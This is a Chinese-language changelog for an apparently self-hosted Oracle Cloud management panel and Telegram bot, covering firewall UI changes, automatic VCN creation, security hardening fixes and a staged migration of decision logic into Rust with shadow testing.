# 更新日志 / Changelog

> [English version](CHANGELOG.en.md)

版本规则：语义化版本（主版本.次版本.修订号）。
- 加功能：次版本 +1（如 1.0.0 → 1.1.0）
- 修 Bug / 小改动：修订号 +1（如 1.0.0 → 1.0.1）
- 大重构 / 不兼容改动：主版本 +1

## [3.76] - 2026-12-30

- **Rust batch45（web/deps 判定核）整合，shadow 先行**：15/17 op 接线（current_user/recent_auth/actor_role/require_privileged/require_admin、regions_cache_hit、region_codes/counts、effective/validate_region、client_key、oci_status、error/sanitized/oci_error_response），未接线 2 op（client_cache_clear、deps_constants）fail-closed 只走 Python。语义校验全 op 绑定实际 payload 整值核对（auth/role 放行与拒绝两方向、区域/缓存/状态码/错误响应同理），payload 缺失或伪造结果一律回退 Python；严格类型等值（bool≠int）；extra 纯 JSON 校验拒绝 NaN/Infinity。生产未把 batch45 加入 `MBOT_RUST_EXEC_MODULES` 白名单前不执行 Rust（fail-closed），shadow 差分 53 例 compared 52、mismatch 0，on 须显式列名。另修测试隔离：unittest 进程默认禁发 mbark 双推（不读生产凭据绝对路径，mock 测试显式放行且标题加 [test] 前缀），流量卫士补 mbark 双推。

## [3.75] - 2026-12-30

- **防火墙页头改两行，修复手机整页横向滚动**：v3.73/v3.74 把账号、区域、云/本机标签、刷新挤在一行（nowrap + 横向滚动 + 下拉最小宽度），390px 手机上整页被撑宽、左右横滚，内容被裁出屏幕。现在页头拆两行：第一行账号 | 区域（等宽下拉），第二行云防火墙 / 本机防火墙标签（等分满宽）+ 刷新；每行 flex 等分、`min-width: 0`，长选项名截断，不再横滚。390px 真渲染截图验证 `scrollWidth == 390` 无溢出。新增回归测试 `tests/test_firewall_two_rows_v375.py`。

## [3.74] - 2026-12-30

- **云防火墙 `--vcn-id` 白名单修复 + 账号/区域下拉加宽**：v3.73 租户列表逐 VCN 列安全列表用了 `--vcn-id`，但 OCI CLI 参数白名单（`oci/client.py`，防选项注入）没收这个 flag，真机直接报「不允许的 OCI CLI 参数：'--vcn-id'」加载失败（单测 FakeCli 不走白名单所以没拦住）。现在 `--vcn-id` 加入值型 flag 白名单，Rust batch38 判定核（pure spec + main.rs）同步；全仓审计其余 OCI flag 无遗漏。防火墙页头账号/区域下拉在手机一行布局里被 flex 挤成一个字宽，现设最小宽度（账号 168px、区域 148px）并允许横向滑动。新增回归测试 `tests/test_firewall_vcn_id_v374.py`（含白名单实走校验）。

## [3.73] - 2026-12-30

- **防火墙页重排：一行标签 + 云防火墙自动整个租户**：页头改成一行「账号 | 区域 | 云防火墙 | 本机防火墙」（云在前、本机在后，手机端横向滑动不堆叠），点标签切换两层，不再上下平铺。选云防火墙自动列整个租户（当前账号+区域）全部 VCN 的安全列表与全部 NSG，不用先选实例；新增只读接口 `GET /api/firewall/tenant`，一键放行改直选目标安全列表/NSG（后端 `preview_allow_target`，不用实例）。实例列表只保留作来源 IP 下拉提示（上下关联）。新增回归测试 `tests/test_firewall_tenant_v373.py`。

## [3.72] - 2026-12-30

- **本机 UFW 规则分类分组折叠 + 紧凑一行**：此前本机规则 100+ 条平铺（Fail2Ban 封禁与 SSH 白名单占绝大多数），手机上要滑很久、每条还有大红删除按钮。现在后端按备注/动作分类（`web/local_ufw.py` 的 `classify_rule`，接口带 `category` 与分组计数）：放行、手动、SSH 白名单、Fail2Ban 封禁四组，组头显示计数；放行/手动默认展开，SSH 白名单/Fail2Ban 大组默认折叠点开看明细，页首汇总各组条数。筛选时自动展开有命中的组并显示命中/总条数，清空恢复默认折叠。规则改紧凑一行（徽标+目标←来源+备注截断，悬停看全备注），删除改小按钮不再大红全宽。新增回归测试 `tests/test_local_ufw_groups_v372.py`。

## [3.71] - 2026-12-30

- **收信邮箱改名「Worker邮件」+ 未配置一键部署引导**：侧边栏菜单、页标题、机器人菜单 53 同步改名，与「OCI 发信」「Cloudflare DNS」类别分开。页内「接码平台」卡与侧边栏接码外链一并删除（TextVerified 已作废，不再保留接码入口）。还没设置 Worker 时，页首出现引导卡：Cloudflare 一键部署按钮（部署开源项目 jimu2000/mail 到自己的 Cloudflare 账号）+ GitHub 安装教程链接，部署完回填 Worker 地址与管理员密码即可；已配置时引导卡自动隐藏。新增回归测试 `tests/test_worker_mail_v371.py`。

## [3.70] - 2026-12-30

- **上下关联全量审计（手填改下拉 + 重复类别改名）**：逐页审计 24 个页面，手填域名/账号/实例/子网/镜像共 18 处改下拉关联（手填只作显式兜底）：创建页可用域/子网改自动关联下拉（新区自动建网，不手填 OCID）；巡检目标改实例下拉（默认全部）；SSH 主机添加可从实例导入名称/IP；终端连接下拉加入已有实例；收信邮箱域名列表带已绑定域名提示、历史地址带已知地址提示；OCI 发信发件人带已批准发件人/已绑定域名提示；Cloudflare DNS 记录值与防火墙来源带实例 IP 提示；对象存储补账号+区域下拉（此前只有默认账号，后端本就支持 profile/region）；抢机计划补账号下拉。重复类别改名区分：主机→SSH 主机、任务管理→抢机任务、DNS 管理→Cloudflare DNS、域名→域名绑定、安全防护→实例安全守护、云监控→流量看门狗（与 OCI 发信/收信邮箱同规）。本就下拉优先的（域名绑定、救机、启动盘缩容、SFTP、配额/GFW/防火墙账号区域等）核查无误；合法手填保留：外部收件人、Bark 地址、子域名前缀、Bucket 名、cron、确认名。新增回归测试 `tests/test_linkage_audit_v370.py`。

## [3.69] - 2026-12-30

- **OCI 发信页域名自动下拉（与 Cloudflare / 收信邮箱关联）**：此前 Email 页与「DNS 管理」「收信邮箱」类别重复、发件域名还要手填。现在侧边栏改名「OCI 发信」与收信/DNS 分开；新增 `GET /api/email/bound-domains` 合并 Cloudflare Zones ∪ 收信邮箱域名（配置 ∪ Worker）∪ OCI 已建发件域名，去重标注来源，任一来源未配置/失败只降级该来源。搭建向导与新建发件人域名的输入框改为已绑定域名下拉框（带来源标注），选「手动输入其他域名」才出现手填框；向导开始后发件人自动填 `noreply@所选域名`。新增回归测试 `tests/test_email_bound_domains_v369.py`。

## [3.68] - 2026-12-30

- **防火墙页补本机 UFW + 移动端重做**：此前防火墙页只有 OCI 安全列表 / NSG（云层），面板本机 UFW 没放行时云层开了也不通、还无处可查。现在页首新增「本机防火墙（UFW）」区：状态/默认策略/规则列表（动作、目标、来源、备注）、添加规则（放行/拒绝/限速、端口、协议、来源 CIDR、备注）、删除规则、启用/停用，全部两步确认；防锁死守卫——无 ALLOW IN 规则时拒绝启用、启用中拒绝删除最后一条 ALLOW IN，命令 argv 执行无 shell，复杂规则（出方向等）标注命令行管理不乱删。云层区改名「云防火墙」与本机区分。CSS 重做：去掉模板全部内联 style，卡片统一标题/内边距（此前正文贴边）、字段带标签、规则改卡片列表、云规则表补 `data` 样式（此前 class 写错无样式），手机端页头/表单/按钮全宽堆叠不再重叠挤压。新增回归测试 `tests/test_local_ufw_v368.py`。

## [3.67] - 2026-12-30

- **新区自动建网络**：账号刚订阅新区（无 VCN/子网）时，区域发现挑不到子网、开机只能报错让用户去控制台手建。现在发现不到可用子网时自动建一套并回写 `region_plans.json`：VCN `mbot-vcn`（10.0.0.0/16）+ IGW `mbot-igw` + 默认路由表 `0.0.0.0/0`→IGW + 默认安全列表放行 SSH 端口（22 与默认 SSH 端口，保留原有规则）+ 区域级公有子网 `mbot-public-subnet`（10.0.0.0/24）。幂等：固定显示名，中途失败下次复用已建 VCN/IGW 只补缺项；已有多个可用子网分不出公有时不建不猜；建网失败（如账号缺 `manage virtual-network-family` 策略）只记日志并回退旧行为，不阻塞表单。设 `MBOT_AUTO_CREATE_NETWORK=0` 可关（只读发现）。新增回归测试 `tests/test_auto_network_v367.py`。

## [3.66] - 2026-12-30

- **大阪开机误报 429 + 跨区子网拦截**：新区 region plan 有 AD/镜像但缺 `subnet_id` 时，部署默认值回退主区子网，大阪任务带新加坡子网 launch 报 `NotAuthorizedOrNotFound`；且第一次报错的随机 `opc-request-id` 恰含 "429" 子串，被裸数字错误模式误判限流退避。修复：错误分类具体错误码优先、裸 "429"/"404" 垫底（Python 与 Rust oci-readonly 同步）；创建默认值子网区域不一致时留空、创建接口与抢机入口提交前校验子网区域、机器人 `deploy_region_mismatch` 同步查子网。新增回归测试 `tests/test_osaka_subnet_429_v366.py`。

## [3.65] - 2026-12-30

- **DD 安全加固补漏（舰队审计）**：`dd_security.sh` 核查四项完整性——`20auto-upgrades` 每日自动更新文件、CrowdSec 缺失自动安装（失败记失败清单报警）、mbark 双推凭据 `/root/.mbark_alerts` 缺失/不完整记 `mbark-alerts-missing` 不再静默、SSH 密码登录仅在调用方确认用户自备公钥已在 `authorized_keys` 且明确授权（`MBOT_DISABLE_PASSWORD_AUTH=1`）时关闭并以 `sshd -T` 核验（无公钥保持密码登录防锁死，guard 公钥不算）。新增回归测试 `tests/test_dd_security_hardening_v365.py`。

## [3.64] - 2026-12-29

- **Rust 加速四批接线整合（新增 120 op wired，切 on）**：A batch115–119 接线 26/103（boot_form/cloudflare/traffic_guard/auto_release 纯判定，规格不一致形态守卫只走 Python）；B tgbot batch101/102/104/107/108/109/110/114 接线 22 op；C oci batch21/22/24/27/30/31/32/34/35/37/38 接线 42/95；D web batch42/46/47 接线 30 op。wired 合计 150 op（旧 30 + 新 120），`_WIRING` 注册表与 `_OPS` 集合一致、未接线 op 三态一律只走 Python fail-closed；IO/时钟/env/store 读取在 dispatch 前由 Python 完成、副作用 dispatch 后由 Python 恰执行一次、密钥不跨桥、result 精确键集+类型+语义校验，任一失败自动回退 Python。四批 shadow 双跑差分复跑全过：A 103 例 compared 74/on served 75、B 56 例 47/47、C 101 例 96/109、D 136 例 130/173，mismatch/invalid_result/run_failed/fallback 全 0；桥+接线+daemon 测试 79/79。生产 `MBOT_RUST_EXEC=on`，`MBOT_RUST_EXEC_MODULES` 显式合并既有 batch112,batch114,state-file,oci-readonly,machine-ops 与新增 batch115,batch116,batch101,batch102,batch104,batch107,batch108,batch109,batch110,batch21,batch22,batch24,batch27,batch30,batch31,batch32,batch34,batch35,batch37,batch38,batch42,batch46,batch47（batch117/119 独立脚本环境无桥+验签二进制、列名亦 fail-closed，不列）；新二进制构建入 rust-bin、chmod 755、SHA256SUMS 验签后才执行，回滚改 off 重启即回 Python。

## [3.63] - 2026-12-29

- **Rust 执行层三/四/五批接线 + 长驻 daemon，切 on**：state-file 10/11、oci-readonly 1/4、machine-ops 14/14 共 25/29 op 在已证明纯 Python 调用点接线（`wired=True`，清单与纯度证明见 `RUST-BRIDGE-WIRING.md`；IO/时钟/env/store 读取在 dispatch 前由 Python 完成、副作用在 dispatch 后由 Python 恰执行一次、语义差异输入形态守卫只走 Python；auth_record_validate/build_request/signing_material/pagination_decision 无纯调用点保持 `wired=False` fail-closed）。shadow 双跑差分真实调用点三态返回值/异常/副作用全一致（mismatch 0、on fallback 0）。新增 `rust/daemon` 长驻判定服务（std-only、stdin/stdout NDJSON 行协议、内嵌第一/二批 5 个热 op、文案表只解析一次，exec 中位 2.454ms → daemon 0.044ms）；`MBOT_RUST_DAEMON=on/off` 默认 off，桥按握手 ops 清单路由（清单须为 wired 非空子集，未内嵌已接线 op 直走 exec 核、不杀 daemon，多报未知 op 拒绝启用），daemon 任一失败回退 exec 再回退 Python，off 即关进程回滚。差分 daemon vs exec 2269/2270（1 条已知浮点渲染分歧，daemon 与 Python 一致）；桥+daemon 测试 68/68。生产切 `MBOT_RUST_EXEC=on`、`MBOT_RUST_EXEC_MODULES=batch112,batch114,state-file,oci-readonly,machine-ops`、`MBOT_RUST_DAEMON=on`，回滚改 off 重启即回 Python/exec。

## [3.62] - 2026-12-29

- **Rust 执行层第三/四/五批判定核（合并≠on，shadow 不 on）**：新增三 crate（std-only、无依赖、无网络/文件/进程 IO，Python 仍执行全部动作）：`rust/state-file` 状态与文件层 11 ops（原子写计划/安全路径/权限计划/凭据·任务·auth 记录校验/预设·区域计划校验，差分 464/464、cargo 13/13）；`rust/oci-readonly` OCI 只读 4 ops（build_request/signing_material 只 GET/HEAD、私钥不进 Rust、parse_response 分类含 429 retryable、pagination_decision，差分 62/62、fuzz 500/500）；`rust/machine-ops` 机器操作 14 ops（host key pin/SSH 端口试探/DD 保护目标 fail-closed/DD 密码与公钥校验/SFTP·TFTP·控制台·证书判定，差分 810/810、cargo 8/8）。桥注册三模块 29 ops 全部 `wired=False`（无已证明纯调用点前只走 Python），result 键白名单+核心字段语义校验；`MBOT_RUST_EXEC_MODULES` 未设改为不放行任何模块（显式列名才放行，fail-closed）；install 清单生成失败删旧 SHA256SUMS。桥测试 57/57。按老二 56 项审计清单（门禁/凭据/文件原子写/签名重试/SSH host key/判定即扳机/fail-safe 分级）自检，P1 清零才合并、合并≠on。

## [3.61] - 2026-12-29

- **Rust 执行层第二批判定核（合并≠on）**：instance-state/quota-guard/scheduler-decision/tgroute 四 crate 补 main，capacity-retry 补 1MiB 上限；桥硬化：payload 保留键拒绝、result 语义校验（长度/ASCII 字符集/数值界、拒 CR/LF/DEL）、信封版本严格校验、shadow 七计数防漏记、接线清单 `_WIRING`（已接线 5 op，未接线只走 Python）、op 回显必带、install 生成 SHA256SUMS+chmod 755、无清单 shadow/on 失败关闭。桥测试 57/57。部署 shadow 观察，判定模块不 on，`MBOT_RUST_EXEC_MODULES` 显式列 batch112,batch114。

## [3.60] - 2026-12-28

- **Rust 执行层第一批接线（batch112/114 双跑）**：新增 `rust_bridge.py`，开关 `MBOT_RUST_EXEC=off/shadow/on`（默认 off，未知值按 off）、`MBOT_RUST_EXEC_MODULES` 未设=全部已接线、空=不放行（fail-closed）；接 mbot_config 纯函数（parse_bool/parse_chat/clean/unquote）与 i18n（normalize_lang/translate_text），shadow 以 Python 为准不一致只告警（限频、只记哈希），on 以 Rust 为准失败回退 Python，副作用只由 Python 产生。安全：二进制白名单限定 rust-bin 内（软链逃逸拒绝、无 env 覆盖路径、无 shell、最小 env）、stdin 1MiB/stdout 1MiB/stderr 64KiB 上限超限杀进程组、result 按 op 深校验拒 calls/logs 标记、shadow 并发闸+限频。batch114 文案表同步生产 STRINGS（533 键）重新生成夹具，差分 2113/2113、batch112 1080/1080，真实文案差分 1066/1066；新增 `tests/test_rust_bridge.py` 10 项。部署默认 off/shadow 观察，不直接 on。

## [3.59] - 2026-12-26

- **菜单卡顿优化（优化 A–F）**：`/api/tasks` 改摘要响应 + `limit=100`（样本 3.70MB → 60KB，gzip 约 1.7KB）；静态资源带版本哈希时 `immutable` 长缓存并启用 gzip；Telegram 菜单先发占位消息再 edit 更新，费用查询并行且并发限 3；cloudreport 复用共享缓存；objectstorage/rescue 同步阻塞调用改 `to_thread`；`oci_cache` 预热淘汰与负缓存退避，避免冷启动与失败重试放大延迟。
- **安全审计（本地静态审计 + Gemini 双审，GPT 无可用通道）**：无 P0；P1 两条、P2 六条已修复，相关测试套件全过（含新增 `tests/test_menu_perf_optimizations.py` 及 cloudreport/perf/oci_cache/handlers_extra 更新用例）。

## [3.58] - 2026-12-26

- **batch109-batch119 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch109-core/`（tgbot/bind_domain 27 ops，差分 6153/6153）、`rust/batch110-core/`（tgbot 小模块 37 ops，9460/9460）、`rust/batch111-core/`（tgbot/watchdog_auto 21 ops，4194/4194）、`rust/batch112-core/`（mbot_config 27 ops，1080/1080）、`rust/batch113-core/`（mcp_server 27 ops，1674/1674）、`rust/batch114-core/`（tgbot/i18n 14 ops，2115/2115）、`rust/batch115-core/`（tgbot/boot_form 32 ops，3424/3424）、`rust/batch116-core/`（clouds/cloudflare 22 ops，972/972）、`rust/batch117-core/`（scripts/oracle_traffic_guard 32 ops，1631/1631）、`rust/batch118-core/`（clouds 小模块 9 ops，1141/1141）、`rust/batch119-core/`（scripts/auto_release 8 ops，656/656）；差分合计 32500/32500，schema_version=1 JSON stdin/stdout、stdin 1MiB 上限显式拒绝（take(1048577) 模式，文案统一 `input exceeds 1MiB`）、错误信封各 3/3、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。
- **安全审计（本地静态审计 + Gemini 双审，GPT 无可用通道）**：集成前审计 batch111-119，修复 P1 两条（batch113 redact 带引号口令与 Unicode 前置漏脱敏、batch115 cloud-init 重复 `write_files` 覆盖 sshd 配置）与 P2 三条（batch114 format width/precision 无上限可致 20MB 输出/panic、batch115 ssh_port 未校验、batch119 repo/path/ref 未校验可污染安装命令），Rust 与 Python 规格镜像同修并加差分夹具复验；Gemini 误报项（111 attempts DoS、116 分页死循环/%2f 绕过、112 symlink、118 大小写）逐条核实驳回。执行层红线：calls 必须 argv 执行禁 `sh -c` 拼接、命令白名单、stdout 上限、路径规范化限定基目录。

## [3.57] - 2026-12-26

- **修复 dd_security.sh 两条 UFW P0**：P0-1 防锁机——SSH/80/443 放行带 `mbot-dd-security` comment 标记，任一 allow 失败、`ufw show added` 核验不到标记规则、或 SSH 端口与目标端口不一致时，跳过清理与 `ufw enable` 并记录失败，不再无条件启用防火墙；P0-2 防误删——清理只删除带 `mbot-dd-security` 标记且端口不在 {SSH,80,443} 的过期 ALLOW IN 规则，用户自定义无标记规则一律保留。顺序改为先加并核验、再清理过期自有规则、最后 default deny + enable。mock 测试覆盖 allow 失败不 enable、核验不到 SSH 规则不 enable、自定义规则保留、带标记过期规则删除。

## [3.56] - 2026-12-25

- **batch99-batch108 纯逻辑 Rust 统一入仓（影子池，handlers_extra/handlers_client/handlers/handlers_menu/bot+client_ops 全覆盖）**：`rust/batch99-core/`（tgbot/handlers_extra 后段六收尾 9 ops，差分 936/936，handlers_extra 全覆盖）、`rust/batch100-core/`（tgbot/handlers_client 前段 SSH host-key/命令执行 29 ops，3654/3654）、`rust/batch101-core/`（handlers_client 中段一 22 ops，2200/2200）、`rust/batch102-core/`（handlers_client 中段二 15 ops，1260/1260）、`rust/batch103-core/`（handlers_client 中段三 uploadapi/文档/文本分发 7 ops，364/364）、`rust/batch104-core/`（handlers_client 后段内存/清理 21 ops，1659/1659，handlers_client 全覆盖）、`rust/batch105-core/`（tgbot/handlers 前段文本/菜单状态/缓存/命令 25 ops，1825/1825）、`rust/batch106-core/`（tgbot/handlers 后段 CPU/详情/动作/confirm/取消/错误 9 ops，693/693，handlers 全覆盖）、`rust/batch107-core/`（tgbot/handlers_menu 27 ops，4248/4248，handlers_menu 全覆盖）、`rust/batch108-core/`（tgbot/bot+client_ops 17 ops，2850/2850，bot+client_ops 全覆盖）；差分合计 19689/19689，schema_version=1 JSON stdin/stdout、stdin 1MiB 上限显式拒绝（take(1048577) 模式）、错误信封各 3/3、cargo test 各 4/4、fuzz 全过（700-2900/批），直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.55] - 2026-12-25

- **batch89-batch98 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch89-core/`（tgbot/handlers_extra 中段三 45 ops，差分 3285/3285）、`rust/batch90-core/`（中段四 32 ops，2464/2464）、`rust/batch91-core/`（中段五 25 ops，1975/1975）、`rust/batch92-core/`（中段六文本输入前段 26 ops，1716/1716）、`rust/batch93-core/`（中段七 A1 体检/删除预检/confirm 入口 38 ops，3306/3306）、`rust/batch94-core/`（后段一 confirm 后半 17 ops，986/986）、`rust/batch95-core/`（后段二域名/DNS 前段 28 ops，2324/2324）、`rust/batch96-core/`（后段三定时任务前段 9 ops，630/630）、`rust/batch97-core/`（后段四对象存储/防火墙/安全守护 20 ops，1520/1520）、`rust/batch98-core/`（后段五 TFTP/A1/邮箱域名/计划 16 ops，1488/1488）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.54] - 2026-12-25

- **batch87-batch88 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch87-core/`（tgbot/handlers_extra 中段一 33 ops，差分 2244/2244）、`rust/batch88-core/`（tgbot/handlers_extra 中段二 45 ops，差分 3375/3375）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.53] - 2026-12-25

- **batch85-batch86 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch85-core/`（tgbot/handlers_extra 前段 55 ops，差分 331/331）、`rust/batch86-core/`（tgbot/handlers_extra 开机段 24 ops，差分 1128/1128）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.52] - 2026-12-25

- **batch78-batch84 纯逻辑 Rust 统一入仓（影子池，web/routes 全部完成）**：`rust/batch78-core/`（web/routes/instances 前半 26 ops，差分 223/223）、`rust/batch79-core/`（web/routes/instances 中段 12 ops，差分 178/178）、`rust/batch80-core/`（web/routes/instances 后段 12 ops，差分 174/174）、`rust/batch81-core/`（web/security_install 18 ops，差分 267/267）、`rust/batch82-core/`（web/tasks 前半 30 ops，差分 278/278）、`rust/batch83-core/`（web/tasks 中段 11 ops，差分 305/305）、`rust/batch84-core/`（web/tasks 后段 27 ops，差分 319/319）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.51] - 2026-12-25

- **batch73-batch77 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch73-core/`（web/routes/cert 25 ops，差分 159/159）、`rust/batch74-core/`（web/routes/create 18 ops，差分 183/183）、`rust/batch75-core/`（web/routes/email 21 ops，差分 131/131）、`rust/batch76-core/`（web/routes/iam 前半 27 ops，差分 154/154）、`rust/batch77-core/`（web/routes/iam 后半 20 ops，差分 197/197）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.50] - 2026-12-25

- **batch66-batch72 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch66-core/`（web/routes/dns 18 ops，差分 134/134）、`rust/batch67-core/`（web/routes/inspect 25 ops，差分 92/92）、`rust/batch68-core/`（web/routes/quota 15 ops，差分 105/105）、`rust/batch69-core/`（web/routes/rescue 17 ops，差分 107/107）、`rust/batch70-core/`（web/routes/monitor 16 ops，差分 124/124）、`rust/batch71-core/`（web/routes/profiles 15 ops，差分 140/140）、`rust/batch72-core/`（web/routes/boot_backups 13 ops，差分 131/131）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.49] - 2026-12-25

- **batch53-batch65 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch53-core/`（web/routes/security_guard+plans+settings 14 ops，差分 66/66）、`rust/batch54-core/`（web/routes/cloudreport+favorites+bark 16 ops，差分 81/81）、`rust/batch55-core/`（web/routes/gfw+hosts 19 ops，差分 87/87）、`rust/batch56-core/`（web/routes/objectstorage+batch 19 ops，差分 88/88）、`rust/batch57-core/`（web/routes/system+monthly_cost 22 ops，差分 100/100）、`rust/batch58-core/`（web/routes/bind_domain 10 ops，差分 90/90）、`rust/batch59-core/`（web/routes/pages 12 ops，差分 103/103）、`rust/batch60-core/`（web/routes/tftp 9 ops，差分 87/87）、`rust/batch61-core/`（web/routes/volumes 14 ops，差分 90/90）、`rust/batch62-core/`（web/routes/console_rescue 17 ops，差分 89/89）、`rust/batch63-core/`（web/routes/boot_shrink 7 ops，差分 90/90）、`rust/batch64-core/`（web/routes/firewall 10 ops，差分 102/102）、`rust/batch65-core/`（web/routes/mailbox 20 ops，差分 155/155）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.48] - 2026-12-25

- **batch35-batch52 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch35-core/`（oci/rescue 决策 10 ops，差分 93/93）、`rust/batch36-core/`（oci/grabber 9 ops，差分 74/74）、`rust/batch37-core/`（oci/network 13 ops，差分 82/82）、`rust/batch38-core/`（oci/client 7 ops，差分 96/96）、`rust/batch39-core/`（oci/iam 12 ops，差分 81/81）、`rust/batch40-core/`（oci/tftp_server 14 ops，差分 80/80）、`rust/batch41-core/`（oci/sftp_rescue 14 ops，差分 87/87）、`rust/batch42-core/`（web/security 10 ops，差分 119/119）、`rust/batch43-core/`（web/captcha 8 ops，差分 50/50）、`rust/batch44-core/`（web/oci_cache 11 ops，差分 62/62）、`rust/batch45-core/`（web/deps 17 ops，差分 68/68）、`rust/batch46-core/`（web/config 13 ops，差分 73/73）、`rust/batch47-core/`（web/sftp 20 ops，差分 108/108）、`rust/batch48-core/`（web/ssh 组1 26 ops，差分 96/96）、`rust/batch49-core/`（web/ssh 组2 32 ops，差分 115/115）、`rust/batch50-core/`（web/app + telegram_notify 12 ops，差分 72/72）、`rust/batch51-core/`（web/auth + auth_store 未覆盖 23 ops，差分 115/115）、`rust/batch52-core/`（web/routes/auth 20 ops，差分 86/86）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.47] - 2026-12-25

- **batch34 纯逻辑 Rust 入仓（影子池）**：`rust/batch34-core/`（oci/instance 8 ops，差分 57/57、错误信封 3/3、fuzz 800/800、cargo test 4/4）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。
- **修 batch33 超时文案空格**：wait_attachment_decision 超时文案末4与「超时」之间补回空格，与 oci/boot_swap.py 原文一致（pure_spec/Rust/SPEC/夹具同步，差分 51/51、fuzz 800/800 复跑全过）。

## [3.46] - 2026-12-25

- **batch33 纯逻辑 Rust 入仓（影子池）**：`rust/batch33-core/`（oci/boot_swap 8 ops，差分 51/51、错误信封 3/3、fuzz 800/800、cargo test 4/4）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.45] - 2026-12-25

- **batch24 纯逻辑 Rust 入仓（影子池）**：`rust/batch24-core/`（oci/iam_authz 4 ops：action_label/role_allowed/authorize/billing_allowed，动作表 23 项、iam_admin 15 项、readonly 4 项、受保护目标与 Administrators 组守卫，差分 94/94、错误信封 3/3、cargo test 4/4、fuzz 400/400）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限，直接依赖仅 serde_json。老大验收对 oci/iam_authz.py 原文核对并补短 OCID ????/非字符串 target 语义。不接执行、失败回退 Python，Python 源码同步保留。


- **batch11-batch32 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch11-core/`（services2 文案 5 ops，差分 36/36）、`batch12-core/`（keyboards+任务列表 6 ops，36/36）、`batch13-core/`（keyboards 二组 14 ops，38/38）、`batch14-core/`（keyboards 三组 13 ops，47/47）、`batch15-core/`（keyboards 四组 11 ops，35/35）、`batch16-core/`（config 10 ops，54/54）、`batch17-core/`（gfw 7 ops，38/38）、`batch18-core/`（instance_credentials 15 ops，83/83）、`batch19-core/`（dd_init 10 ops，112/112）、`batch20-core/`（dd_init 二组 8 ops，82/82）、`batch21-core/`（public_ip_ranges+protected_admins 12 ops，68/68）、`batch22-core/`（oci/images 5 ops，50/50）、`batch23-core/`（oci/iam_roles 7 ops，66/66，含 protected=None 时 bootstrap 立即定角色不查表、role_label 假值原样返回的语义修正）、`batch24-core/`（oci/iam_authz 4 ops，94/94）、`batch25-core/`（oci/iam_auth 6 ops，59/59）、`batch26-core/`（oci/a1_audit 7 ops，49/49）、`batch27-core/`（oci/boot_backup 9 ops，62/62）、`batch28-core/`（oci/boot_shrink 8 ops，61/61）、`batch29-core/`（oci/console+console_rescue 8 ops，76/76）、`batch30-core/`（oci/email 10 ops，65/65）、`batch31-core/`（oci/iam_profile_binding+objectstorage 10 ops，78/78）、`batch32-core/`（oci/volume 7 ops，58/58）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4（batch23 为 5/5）、fuzz 全过（400-1500/批），直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.43] - 2026-12-25

- **batch2 纯逻辑 Rust 入仓（影子池）**：老五交付 `rust/batch2-core/`（ipv6 解析 parse_sysctl_disabled/parse_global_ipv6、域名绑定 validate_subdomain/build_fqdn/normalize_instance、每日报告 clean/normalize/build_text 共 10 ops，schema_version=1 JSON stdin/stdout，stdin 1MiB 上限），规格逐函数对原文（tgbot/ipv6_toggle.py、bind_domain.py、daily_report.py）核对一致，独立复验差分 70/70、错误信封 3/3、cargo test 4/4；直接依赖仅 serde_json。不接执行、不部署，失败回退 Python，Python 源码同步保留。
- **os_version 增量用例并入 hostinfo**：老五 os_version 独立 crate 与既有 `rust/hostinfo/` 重复不新增，其 45 例差分去重 5 例后 40 例增量并入 hostinfo 差分（逐例对参考实现与 Rust 双核），hostinfo 差分 62→102/102。

